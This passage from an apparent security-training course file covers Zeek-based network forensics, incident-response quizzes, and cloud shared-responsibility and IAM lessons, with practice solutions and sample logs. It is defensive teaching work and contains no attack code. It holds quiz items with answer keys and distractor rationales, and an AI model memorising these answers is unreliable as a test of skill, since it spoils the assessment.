            "breaks": "Cameras see public roads; encrypted DNS and VPNs hide the plates and destinations too; modern malware increasingly resolves through the same encrypted channels browsers use. And cameras only help if they were running: flow and DNS logs exist only where sensors were placed before the incident, which is why collection planning, not analysis skill, decides which cases are solvable."
          },
          "practice": {
            "worked": "Building the mini-timeline from the artifact, narrating each move: normalize first; Zeek logs epoch time, 1735006801 converts to a UTC wall clock; stating the timezone up front prevents the classic two-hour shift this module warns about. Order events: NXDOMAIN for the lookalike at second one, a second attempt three seconds later, then the 443 session at second ten; eleven seconds from failed camouflage to fallback connection. Classification: the domain's lookalike shape against a payments brand plus immediate IP fallback is the hardcoded-C2 pattern. Every step produces a claim a teammate can re-derive from the raw log.",
            "step2": "Nearly finished: you want to corroborate with host-side evidence, and the endpoint's event logs are the obvious source. One judgment remains: state the one thing that must be verified about those logs before they join the timeline, given this module's normalization lesson.",
            "step2sol": "Verify their clock reference and format handling: Windows events store FILETIME in UTC but display in local time, and correlation tools can silently apply the wrong offset; confirm the source's timezone treatment and convert everything to UTC before any cross-correlation, or the eleven-second sequencing becomes fiction.",
            "step3": "Half done: the timeline is built and corroborated. Finish the deliverable: write the three-line intrusion narrative for the report, then name the two log sources that must move to central collection so the next incident needs no endpoint forensics at all.",
            "step3sol": "Narrative: an implant on the endpoint attempted DNS camouflage against a lookalike update domain; resolution failed; it connected directly to a hardcoded IP on 443 for 44 seconds with sustained upload consistent with exfiltration. Missing sources: flow export or full PCAP at the perimeter (re-derive any endpoint's sessions without touching it) and resolver-side DNS query logs (every domain attempted, NXDOMAIN or not; they survive endpoint compromise and expose bypass attempts).",
            "blank": "Blank slate: you are handed 24 hours of Zeek dns.log, conn.log and ssl.log plus the endpoint's Security evtx. Write the complete normalization-and-correlation procedure: the UTC conversion steps, the join keys between sources, and the three anomaly patterns you will hunt first; each defined precisely enough to script."
          },
          "critique": {
            "brief": "An analyst's timeline note makes one assumption that would not survive a defense expert.",
            "code": "Zeek conn.log: 198.51.100.7:443 session,\n215KB out, 44s duration.\nWindows Security 4688 (process create) events\nmatch the window.\nCONCLUSION: exfiltration to 198.51.100.7\nat 14:32 local time.",
            "fix": "Two problems compound: the conclusion asserts purpose; exfiltration; that flow metadata supports but does not prove, since 215KB outbound is equally consistent with backup sync or telemetry; and '14:32 local' silently mixes clock references without stating the UTC conversion or the host's timezone. Correct: state observed facts (direction, volume, duration), label the inference as assessment, and document the exact normalization applied to each source. The broken assumption: that volume plus direction equals exfiltration, and that local time is unambiguous."
          },
          "intro": "<p>Even if an attacker wipes every log on a compromised server, network telemetry captured off-host survives. <strong>Zeek</strong> logs (<code>conn.log</code>, <code>dns.log</code>, <code>ssl.log</code>) plus central Windows/Linux logs let you build a unified <strong>UTC timeline</strong> showing beaconing, DNS tunneling, and data exfiltration.</p>",
          "artifact": {
            "caption": "zeek dns.log + conn.log excerpt (epoch timestamps)",
            "type": "log",
            "body": "# dns.log\n1735006801.042  CAbQ3x  10.10.20.15  51272  UDP  <span class=\"err\">updatex.example-payments.top</span>  A  0.0.0.0  NXDOMAIN\n1735006802.918  CAbQ3y  10.10.20.15  51273  UDP  <span class=\"err\">updatex.example-payments.top</span>  A  0.0.0.0  NXDOMAIN\n# conn.log\n1735006810.221  CxKfL2  10.10.20.15:49152  198.51.100.7:443  tcp  <span class=\"kw\">215836</span>  4411\n<span class=\"cm\"># two failed lookups for a lookalike domain, then a long TLS session to a hardcoded IP</span>",
            "notes": "<p><span class=\"an\">Read</span>NXDOMAIN twice, then nine seconds later a 215 KB outbound TLS session to a fixed IP; hardcoded-C2 fallback behavior. Pivot: match the conn.log UID in ssl.log for the SNI, and align the host's process list at that timestamp.</p>"
          },
          "diagram": {
            "title": "Incident timeline stitch",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><line x1=\"30\" y1=\"100\" x2=\"690\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><rect x=\"50\" y=\"40\" width=\"140\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"120\" y=\"65\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">dns NXDOMAIN x2</text><rect x=\"230\" y=\"40\" width=\"150\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"305\" y=\"65\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">conn TLS 198.51.100.7</text><rect x=\"420\" y=\"40\" width=\"130\" height=\"40\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"485\" y=\"65\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">EDR process list</text><rect x=\"580\" y=\"40\" width=\"110\" height=\"40\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"635\" y=\"65\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">UTC timeline</text><line x1=\"120\" y1=\"80\" x2=\"120\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"305\" y1=\"80\" x2=\"305\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"485\" y1=\"80\" x2=\"485\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"635\" y1=\"80\" x2=\"635\" y2=\"100\" stroke=\"hsl(217 32% 30%)\"/></svg>"
          },
          "explain": "<div class=\"explain\"><h4>What Zeek logs tell you (even with HTTPS)</h4><p>You do not need full TLS decryption to spot an attack in network metadata:</p><ul><li><strong><code>conn.log</code></strong>: source/destination IPs, ports, duration, and <strong>bytes uploaded vs. downloaded</strong>. A sudden 215 KB upload to a rare IP over 44 seconds stands out immediately.</li><li><strong><code>dns.log</code></strong>: exposes newly registered domains, DGA (random-looking) hostnames, and high-volume TXT queries (DNS tunneling).</li><li><strong><code>ssl.log</code></strong>: logs SNI hostnames, certificate subjects/issuers, and JA3/JA4 TLS client fingerprints.</li></ul><h4>Building an accurate timeline</h4><p>Always normalize every log source to <strong>UTC</strong> before merging them. A clean 2-hour offset across every single event is a timezone mismatch, not clock drift.</p><h4>Common traps</h4><ul><li>Do not confuse a fixed timezone offset (constant 2 hours) with gradual clock drift (slowly widening over days).</li></ul></div>",
          "simple": {
            "title": "Normalize to UTC",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">Zeek + logs</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">UTC baseline</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">timeline</text></svg>"
          },
          "recall": "Off-host Zeek logs (conn, dns, ssl) survive host compromise and expose exfiltration even over HTTPS. Always normalize all logs to UTC first.",
          "quiz": [
            {
              "q": "In the Zeek excerpt, what makes the 198.51.100.7:443 session suspicious?",
              "o": [
                "Port 443 is unusual for outbound traffic on workstations",
                "It follows two NXDOMAIN lookups for a lookalike domain; consistent with a hardcoded-IP fallback after DNS failed",
                "The byte count is far too large for HTTPS traffic",
                "The source port 49152 is reserved for Windows services"
              ],
              "a": 1,
              "why": "Failed resolution immediately preceding a direct-to-IP session is the signature of malware that embeds its C2 address; legitimate clients retry DNS instead.",
              "d": {
                "0": "Port 443 is the most common outbound port on any network; its choice is camouflage, which is exactly why the analyst must not treat the port itself as unusual or as exculpating.",
                "2": "Volume judgment needs a baseline; 215KB over 44 seconds is unremarkable for browsing and unremarkable for exfil; the byte count alone discriminates nothing.",
                "3": "49152 is the first dynamic or ephemeral port in the standard range; clients pick it routinely; source ports identify sessions, not services."
              }
            },
            {
              "q": "Building a timeline, you notice Windows event times run 2 hours behind Zeek timestamps. First fix?",
              "o": [
                "Subtract 2 hours from the Zeek data to align them",
                "Normalize all sources to UTC (or a recorded fixed offset) before correlating; raw timezone mix is the leading cause of broken timelines",
                "Trust the event log times exclusively as the master clock",
                "Discard the Zeek data as unreliable"
              ],
              "a": 1,
              "why": "Sources record in local time or UTC with varying offsets; normalization to one reference is step one, before any correlation or ordering.",
              "d": {
                "0": "Shifting Zeek to match the event log doubles down on local-time ambiguity; Zeek's epoch timestamps are already absolute UTC; move the local-time source into UTC, not the reverse.",
                "2": "Exactly two hours with zero drift across the whole timeline is a timezone offset, not drift; drift accumulates unevenly; resyncing the sensor treats a labeling problem as a hardware one.",
                "3": "Neither source is unreliable; a constant offset is fully explainable and correctable; discarding the highest-signal source to avoid a conversion step is how timelines lose their best evidence."
              }
            },
            {
              "q": "An attacker with admin rights clears the Security event log on the compromised host. Which evidence still covers that window?",
              "o": [
                "The local Security log, once cleared, is gone forever",
                "Forwarded/centralized log collection and network flow records captured before deletion",
                "The $MFT, which logs all event-log activity",
                "Prefetch, which retains cleared event entries"
              ],
              "a": 1,
              "why": "Centralized forwarding and network telemetry exist outside the attacker's control on the compromised host; exactly why both belong in every collection plan.",
              "d": {
                "0": "The option concedes the premise while the question asks what still covers the window; centralized and network sources exist precisely because local logs are attacker-controllable.",
                "2": "The $MFT records filesystem activity, not event-log service operations; it cannot witness a log-clearing run; category confusion, not evidence.",
                "3": "Prefetch records program executions; it can show that the clearing tool ran, but retains none of the cleared entries themselves; it proves the clearing, not the content."
              }
            },
            {
              "q": "Zeek's ssl.log shows the SNI and certificate details for the 443 session, but nothing about the URLs or data transferred. Applying the l1 crypto lesson on what encryption hides, why exactly can Zeek see the certificate exchange but not the request path?",
              "o": [
                "Zeek's parser does not support modern TLS versions; upgrade Zeek",
                "The TLS handshake; including the certificate and the SNI; travels in cleartext by design: the l1 lesson is that encryption protects application payload after key agreement, while handshake metadata predates the session keys and stays visible; the request path is inside the encrypted application data",
                "Certificates are public documents posted on the internet, so Zeek reads them from the CA's website",
                "SNI is only visible when the session uses port 443"
              ],
              "a": 1,
              "why": "Handshake messages precede session keys, so metadata like SNI and certificates is observable; everything after Finished; the request path included; is ciphertext to a passive sensor.",
              "d": {
                "0": "Zeek parses modern TLS handshakes fine; and newer TLS actually encrypts more of the handshake (certificates), making the metadata-visibility question more structural, not less; the parser is not the limit.",
                "2": "Certificates are presented during the handshake on the wire; a passive sensor reads what transits; no CA lookup is involved, and publication has nothing to do with capture.",
                "3": "SNI visibility follows from the handshake's cleartext extension field, not from the port number; run the same TLS on 8443 and the SNI is equally visible."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "Ransomware is actively encrypting a file server. What is the correct first acquisition?",
          "o": [
            "Disk image first; the encrypted files matter most",
            "RAM capture and live network state, hashed and logged, before any power event",
            "Reboot into safe mode to stop the encryption",
            "Disconnect the network and leave the server running for a week"
          ],
          "a": 1,
          "why": "Memory holds encryption keys, the C2 configuration and live sockets; all of it vanishes at power-off while disk content survives.",
          "d": {
            "0": "Disk-first inverts the order of volatility; the encrypted files on disk survive power-off while the keys in memory do not; imaging first preserves the copyable data and destroys the irreplaceable state.",
            "2": "Rebooting into safe mode stops the encryption but destroys the running state; keys, injected code, live C2; and alerts the operator that response has begun; capture first, then stop the bleeding.",
            "3": "Disconnecting the network is a reasonable containment step, but leaving the server running for a week is neither acquisition nor containment; evidence degrades and the attacker adapts while you wait."
          }
        },
        {
          "q": "Volatility pslist returns 61 processes, psscan returns 64. Interpretation?",
          "o": [
            "Normal kernel accounting differences between the two plugins",
            "Three unlinked processes; pool scanning reveals what list-walking misses, consistent with rootkit behavior",
            "A corrupted capture that must be re-acquired",
            "pslist excludes services by design"
          ],
          "a": 1,
          "why": "The psscan-vs-pslist delta is the standard anti-stealth check; hidden processes hide from the list, not from pool tags.",
          "d": {
            "0": "The two plugins do not share an accounting model to differ by exactly three; pslist walks the active list, psscan carves pool tags; a clean delta is a signal, not rounding error.",
            "2": "A corrupted capture would corrupt structures everywhere, not selectively hide exactly three processes from one plugin while another still sees them; re-acquisition destroys the live state you cannot recreate.",
            "3": "pslist walks every entry on the active process list, services included; the exclusion story does not survive the plugin's actual mechanism."
          }
        },
        {
          "q": "MFT: svcupdt.exe created in Users/public/Downloads at 03:11. Prefetch: two executions by 03:12. USBSTOR: Kingston stick first seen 03:10. Timeline conclusion?",
          "o": [
            "Windows Update installed the binary overnight",
            "USB insertion followed by manual copy and execution; hands-on-keyboard activity in a three-minute window",
            "The user visited a website that auto-downloaded the file",
            "Clock skew coincidentally aligned unrelated events"
          ],
          "a": 1,
          "why": "Device arrival, file creation and repeated execution in sequence reconstruct human action; an insider or physical-access scenario.",
          "d": {
            "0": "Windows Update writes into system-managed paths with installer prefetch names; an unsigned binary in a user Downloads folder does not match that profile.",
            "2": "A website auto-download typically leaves browser-cache and download-manager artifacts and a different process ancestry; the USB arrival one minute earlier is the discriminating evidence.",
            "3": "Clock skew produces inconsistent, drifting offsets; three artifacts aligning to the minute in a causal order is the opposite of coincidence."
          }
        },
        {
          "q": "Event log timestamps differ from Zeek by exactly 2 hours across the whole timeline. Root cause and fix?",
          "o": [
            "The logs are unreliable; exclude the event log entirely",
            "Timezone/UTC offset mismatch; normalize all sources to UTC before correlating",
            "Zeek sensor clock drift; resync the sensor and re-collect",
            "Adopt the event log as the master clock and shift Zeek"
          ],
          "a": 1,
          "why": "A constant offset is the classic local-time-versus-UTC mix; normalization to one reference must precede any correlation.",
          "d": {
            "0": "Excluding an entire source because of a fixable offset destroys evidence; a constant two-hour shift is fully explainable and correctable; unreliable and mislabeled are different things.",
            "2": "Sensor drift produces uneven, growing offsets; exactly two hours across the whole timeline is a timezone configuration, not a clock problem; resyncing and re-collecting cannot be done after the fact anyway.",
            "3": "Shifting Zeek to match local-time event logs doubles down on the ambiguity; Zeek's epoch is already absolute UTC; normalize the local-time source into UTC, not the reverse."
          }
        },
        {
          "q": "Defense counsel challenges your disk image. Strongest integrity proof?",
          "o": [
            "The examiner's professional certification",
            "The acquisition-time SHA-256 recorded in the chain-of-custody log matching the analyzed image",
            "The imaging tool's vendor reputation",
            "A notarized copy of the final report"
          ],
          "a": 1,
          "why": "Matching hashes demonstrate the analyzed copy equals the acquired data; credentials and branding support credibility but prove nothing about the bits.",
          "d": {
            "0": "Certifications establish examiner competence; they say nothing about whether the analyzed copy equals the acquired data; credentials are context, not verification.",
            "2": "Vendor reputation is marketing; the imaging tool being well-known does not bind a specific image to a specific acquisition.",
            "3": "A notarized report notarizes the document, not the bits; the matching hash pair is the only claim in the list that ties analysis copy to acquisition event."
          }
        }
      ]
    },
    {
      "id": "cloud",
      "title": "Cloud Security",
      "code": "CLD",
      "skill": "Audit cloud IAM policies, storage exposure, Kubernetes workload configs and serverless functions for the misconfigurations attackers actually exploit.",
      "blurb": "Shared responsibility, IAM and storage exposure, Kubernetes hardening, serverless appsec.",
      "tags": "aws iam s3 bucket policy kubernetes rbac securitycontext tfsec lambda serverless",
      "subs": [
        {
          "id": "shared",
          "title": "Shared responsibility model",
          "mins": 8,
          "puzzle": {
            "q": "A startup migrates from self-managed MySQL on EC2 to RDS. Their engineer celebrates: AWS handles patching now, so we can drop patch management from our runbook. Six months later their compliance audit fails with 'unpatched database engine'. Both statements are true. What changed?",
            "hint": "RDS moves some patching to the provider; count which parts of the patching story moved, and which did not.",
            "answer": "RDS takes over engine patching on managed instances (provider side), but the customer still owns database user passwords, parameter groups, network exposure through security groups and backup configuration; the artifact's table shows exactly this split. The audit failure was not about the engine binary; it was about customer-side configuration the engineer assumed had moved. The shared model is per-control, not per-service: every row moves separately."
          },
          "analogy": {
            "model": "Shared responsibility is renting a furnished apartment: the landlord maintains the building, plumbing and locks on common doors; you control who gets your key, what you store inside, and whether you lock your own door.",
            "breaks": "A landlord's duties are fixed by law and a lease; cloud duties are fixed by a service matrix that shifts with every offering; IaaS, PaaS and SaaS redraw the line each time, and provider diagrams compress that complexity into a single curve. And no landlord ever handed you a root key to the building's master lock, while cloud IAM quietly does."
          },
          "practice": {
            "worked": "Classifying the artifact row by row, reasoning per row: hypervisor patching; provider, invisible to you and unauditable by you. Disk wipe on decommission; provider, physical control of their hardware. S3 public-access block; customer, an account-level setting, off by default in older buckets. Security group allowing 0.0.0.0/0; customer, your network exposure decision. RDS engine patching; provider on managed engines. Database user passwords; customer, credentials you issue. The test for each row: who can change the setting without the other party's involvement? That party owns it.",
            "step2": "Nearly finished: the engineer must rebuild the runbook. One judgment remains: drawing on the l2 IAM lesson, which single customer-side control in the artifact's table would you nominate as the runbook's first automated check, and why that one?",
            "step2sol": "The S3 public-access block; it is account-level, one API call to verify, guards the most common mass-exposure failure mode, and least-privilege thinking from l2 IAM extends naturally to storage: default-deny public access is the storage equivalent of least privilege. Automation-friendly, binary to test, catastrophic when missing; the perfect first check.",
            "step3": "Half done: write the three-line cloud configuration review checklist this team will run monthly. Each line must be verifiable by a script, not a human opinion.",
            "step3sol": "One: every bucket; public-access block on, no Principal-wildcard policies (checkable via API). Two: every security group; no 0.0.0.0/0 on management ports except documented exceptions with expiry dates. Three: every RDS instance; no publicly-accessible flag, credentials rotated within policy. The design principle: each check maps to one row of the shared model that a real breach has already exploited, and each is a boolean the API answers.",
            "blank": "Blank slate: your organization is adopting a new SaaS CRM. Produce the shared-responsibility worksheet: for data, identities, configuration, availability and logging; who owns what, which three controls you must verify yourself despite it being SaaS, and the one question to ask the vendor that catches the most common SaaS assumption."
          },
          "critique": {
            "brief": "An architect's design review contains one sentence that quietly relocates entire control families.",
            "code": "We are adopting managed Kubernetes (EKS).\nPatch management, backup and monitoring are\nhandled by AWS under the shared model.\nOur team focuses purely on application code.",
            "fix": "EKS moves control-plane patching to the provider; worker nodes, images, pod specs, RBAC, workload backups and workload monitoring all remain customer-side. Saying AWS handles them under the shared model relocates controls to a party that will never perform them. Correct: enumerate per control who acts, and keep the runbook for everything on the customer side. The broken assumption: managed service means managed everything; the model is a row-by-row table, not a wholesale transfer."
          },
          "intro": "<p>Moving to the cloud does not outsource security. Under the <strong>Shared Responsibility Model</strong>, the cloud provider secures the hardware and underlying platform ('security OF the cloud'), while you remain responsible for your identities, permissions, network rules, and data ('security IN the cloud').</p>",
          "artifact": {
            "caption": "who owns which control: S3 + EC2 + RDS (IaaS/PaaS mix)",
            "type": "table",
            "body": "Control                             Provider  Customer\nHypervisor patching                    P\nDisk wipe on decommission              P\n<span class=\"err\">S3 bucket public-access block          -         X  (off)</span>\n<span class=\"err\">Security group allowing 0.0.0.0/0      -         X</span>\nRDS engine patching                    P\n<span class=\"err\">Database user passwords                -         X</span>\n<span class=\"cm\"># every X here is a customer-side misconfiguration seen in real breaches</span>",
            "notes": "<p><span class=\"an\">Read</span>IaaS shifts more responsibility to the customer than SaaS; 'the provider is secure' never implies 'my bucket is private'. Audit the customer column first; that is where the exploitable defaults live.</p>"
          },
          "diagram": {
            "title": "Shared responsibility by service model",
            "svg": "<svg viewBox=\"0 0 720 200\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><text x=\"90\" y=\"30\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">ON-PREM</text><rect x=\"20\" y=\"40\" width=\"140\" height=\"26\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"90\" y=\"58\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">you: everything</text><text x=\"290\" y=\"30\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">IaaS</text><rect x=\"220\" y=\"40\" width=\"140\" height=\"26\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"290\" y=\"58\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"11\">you: OS and up</text><rect x=\"220\" y=\"66\" width=\"140\" height=\"26\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"290\" y=\"84\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">provider: infra</text><text x=\"490\" y=\"30\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">PaaS</text><rect x=\"420\" y=\"40\" width=\"140\" height=\"26\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"490\" y=\"58\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">you: app + config</text><rect x=\"420\" y=\"66\" width=\"140\" height=\"52\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"490\" y=\"96\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">provider: runtime + infra</text><text x=\"650\" y=\"30\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">SaaS</text><rect x=\"600\" y=\"40\" width=\"100\" height=\"26\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"650\" y=\"58\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">you: identity</text><rect x=\"600\" y=\"66\" width=\"100\" height=\"52\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"650\" y=\"96\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">provider: all else</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>How responsibility shifts by service model</h4><ul><li><strong>IaaS (e.g., EC2 / VMs)</strong>: provider secures physical data centers and hypervisor. YOU patch the OS, configure host firewalls, manage SSH keys, and protect data.</li><li><strong>PaaS / Managed Services (e.g., RDS / Cloud SQL)</strong>: provider patches the OS and database engine. YOU still control security groups (network exposure), IAM access, encryption settings, and database users.</li><li><strong>SaaS (e.g., Microsoft 365 / Google Workspace)</strong>: provider runs the entire app. YOU still control user MFA, sharing permissions, admin roles, and data classification.</li></ul><h4>Common traps</h4><ul><li>Migrating MySQL from EC2 to managed RDS removes OS patching, but if you leave RDS publicly accessible with a weak password or wide security group, it is still your breach.</li></ul></div>",
          "simple": {
            "title": "Who secures what",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"80\" y=\"45\" width=\"250\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"205\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">provider: cloud</text><rect x=\"400\" y=\"45\" width=\"250\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"525\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">customer: config</text></svg>"
          },
          "recall": "Provider secures the cloud platform; you ALWAYS own your IAM identities, network exposure, configurations, and data across IaaS, PaaS, and SaaS.",
          "quiz": [
            {
              "q": "An S3 bucket holding customer PII becomes publicly readable. Who is responsible, and for what?",
              "o": [
                "AWS; for the bucket permission system",
                "The customer; bucket access configuration is always on the customer side of the shared model",
                "Responsibility is shared equally for the permissions failure",
                "The developer who built the application, not the cloud team"
              ],
              "a": 1,
              "why": "S3 access controls are customer-configured by design; the provider guarantees the mechanism, not the settings you choose.",
              "d": {
                "0": "AWS built and operates the permission machinery, and it worked as designed; the failure is a configuration choice; mechanism versus setting is the entire line of the shared model.",
                "2": "Shared equally blurs the model into uselessness; the provider never touches customer bucket ACLs; equal sharing would make every breach nobody's fault.",
                "3": "Blaming the developer skips the organizational question; bucket policy is infrastructure configuration; the finding is that no review process caught a public bucket, whoever clicked."
              }
            },
            {
              "q": "A managed Kubernetes service patches the control plane, but the worker nodes run a 2-year-old image. Who fixes the nodes?",
              "o": [
                "The provider; nodes are part of the managed service",
                "The customer; worker node OS, images and pod specs remain customer responsibility in managed Kubernetes",
                "Nobody; a patched control plane covers the entire cluster",
                "The container base-image vendor"
              ],
              "a": 1,
              "why": "Managed K8s covers the control plane only; node OS lifecycle and workload configuration stay with the customer, and nodes are where workloads actually run.",
              "d": {
                "0": "Nodes are customer-provisioned instances in your account; the provider manages the API endpoint and control plane, not your worker fleet; the customer-side split is the actual model.",
                "2": "A patched control plane cannot patch a kubelet or container runtime on your nodes; workloads run on the customer's side of the line, which is precisely why the split exists.",
                "3": "The base-image vendor publishes images; deploying, updating and running them is customer lifecycle work; no vendor pushes image updates into a running cluster uninvited."
              }
            },
            {
              "q": "In the artifact's table, which unchecked control is most likely to cause mass data exposure this week?",
              "o": [
                "Database user passwords; they are usually rotated and strong",
                "The S3 public-access block being off; one accidental ACL change exposes the whole bucket",
                "Hypervisor patching; providers routinely lag on it",
                "The security group, because 0.0.0.0/0 on port 22 only risks SSH brute force"
              ],
              "a": 1,
              "why": "A disabled public-access block means nothing stands between a misclick and a public bucket; the other rows are slower-burn or lower-impact.",
              "d": {
                "0": "Database passwords may be rotated and strong; but the question asks about mass exposure this week, and credentials do not matter if the bucket beside them is world-readable; relative impact, not relative hygiene, is the criterion.",
                "2": "Hypervisor patching is the provider's best-audited obligation; it is their infrastructure and their brand; the customer cannot even verify it, let alone cause this week's breach with it.",
                "3": "0.0.0.0/0 on port 22 risks more than brute force; key leaks, vulnerable SSH versions, lateral positioning; but even granting it is slower-burn than a public bucket, which needs no credentials at all."
              }
            },
            {
              "q": "The artifact shows a security group allowing 0.0.0.0/0. Your teammate proposes fixing it by allowing 0.0.0.0/0 only on port 443 and requiring IAM-authenticated connections. Reusing the l2 IAM least-privilege lesson, what is the right way to evaluate that proposal?",
              "o": [
                "It is perfect; port 443 plus IAM means nothing else is needed",
                "It applies least privilege at two different layers; network exposure (one port, but still world-reachable) and identity (IAM); and the l2 lesson is that layers compose: world-reachable 443 in front of weak application authentication is still public; scope each layer to its own minimum",
                "Network rules are obsolete once IAM exists; drop the security group entirely",
                "Least privilege applies only to IAM policies, not to network controls"
              ],
              "a": 1,
              "why": "Least privilege is a principle, not a product feature; it applies wherever access is granted, and network plus identity layers must each be minimized because each covers failures the other cannot.",
              "d": {
                "0": "443 open to the world with IAM 'required' is only as strong as the application behind it; the proposal names no application-layer control, and world-reachable is still world-reachable; the two layers do not sum to zero risk.",
                "2": "Dropping the network layer removes defense that covers IAM's own failures; leaked keys, mis-scoped roles, token theft; layered controls exist because each layer's failure mode is different.",
                "3": "Least privilege is a design principle spanning every access decision; network rules, IAM policies, application authorization; confining it to IAM policies is exactly how 0.0.0.0/0 survives reviews."
              }
            }
          ]
        },
        {
          "id": "cloudiam",
          "title": "Cloud IAM & storage misconfiguration",
          "mins": 13,
          "puzzle": {
            "q": "An IAM role carries an explicit deny on s3:DeleteObject. Its permission boundary allows only s3:Get*. The SCP allows s3:*. The identity policy allows s3:*. The bucket policy allows s3:*. Your teammate predicts DeleteObject succeeds because 'all the allows say yes'. Trace the evaluation order; what actually happens, and why did the teammate's mental model fail?",
            "hint": "One of these five statements is not competing with the others; it short-circuits everything.",
            "answer": "DeleteObject is denied: explicit deny wins first in every evaluation path, before SCPs, boundaries or any allow is even consulted. The teammate's model summed the allows; but IAM evaluation is layered gates, not a vote: explicit deny is terminal; then SCPs, then boundaries; only then do identity and resource allows matter, and no matching allow means implicit deny. Five yes votes cannot outvote one explicit no."
          },
          "analogy": {
            "model": "IAM evaluation is airport security with five checkpoints in a fixed order: a flagged warrant (explicit deny) stops you at the door; then visa rules (SCPs), then your employer's travel policy (permission boundary); only at the last desk do your ticket and the gate's list (identity and resource policies) get checked; and no ticket at all means you never board.",
            "breaks": "Airport checkpoints are staffed by one authority; IAM layers are owned by different teams writing policies that interact in ways no single author sees. And the model hides the scariest property: policies are additive across attachments; a role can accumulate five allow statements from five places, so 'who approved this access?' has five different answers."
          },
          "practice": {
            "worked": "Debugging an AccessDenied, narrating the trace: request s3:PutObject by role payments-ec2. Step one: any explicit deny? None. Step two: SCPs; the org allows s3:*, pass. Step three: permission boundary; allows only s3:Get*, fail here. The boundary is the gate most engineers forget exists: it caps everything the identity policy grants, and the artifact's AdministratorAccess-since-2023 pattern is exactly how boundaries get forgotten. Verdict: PutObject denied by the boundary despite three allows; fix the boundary or grant within it.",
            "step2": "Nearly finished: you widen the boundary to include s3:PutObject on the specific backup bucket. One judgment remains: what must you also verify about the identity policy for access to now work, and why can the boundary alone never grant anything?",
            "step2sol": "Boundaries only cap; they grant nothing; the identity (or resource) policy must still allow s3:PutObject on that bucket ARN. Verify the role's identity policy has a matching Allow, or access still fails with the same AccessDenied; a boundary widening that 'does nothing' is the classic misdiagnosis.",
            "step3": "Half done: the EC2 role has held AdministratorAccess since 2023, but CloudTrail shows it only calls s3:PutObject. Finish the remediation plan: the exact steps in order, including the safety net that lets you roll back if the scoped policy misses something.",
            "step3sol": "One: extract the exact action set from 90 days of CloudTrail; actions, resources, conditions. Two: draft the least-privilege policy from observed behavior. Three: attach the scoped policy alongside AdministratorAccess and keep admin for one release cycle. Four: watch CloudTrail for AccessDenied from this role; each one is a missing permission to add. Five: remove AdministratorAccess. Rollback is re-attaching admin; measure-then-cut with an observation window is what makes least privilege survivable.",
